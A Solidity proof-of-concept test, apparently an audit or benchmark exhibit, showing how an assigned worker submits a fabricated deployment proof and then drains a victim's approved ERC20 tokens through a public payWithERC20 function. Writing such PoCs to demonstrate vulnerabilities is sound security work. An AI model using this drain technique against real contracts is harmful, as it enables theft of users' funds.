// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_306_L03_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 projectId;
    bytes32 requestID;

    function _setup() private {
        victim = address(0xBEEF);
        attacker = address(0xA11CE);
        projectId = keccak256("proj-l03");

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            attacker,
            "serverURL",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _measureToken(address(mockToken));

        _setup();

        // Attacker is the assigned worker; submits fabricated proof
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "fabricated-proof");

        // Attacker drains victim's remaining approved tokens via public payWithERC20
        uint256 bal = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), bal, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), bal, "attacker did not drain victim");
    }
}
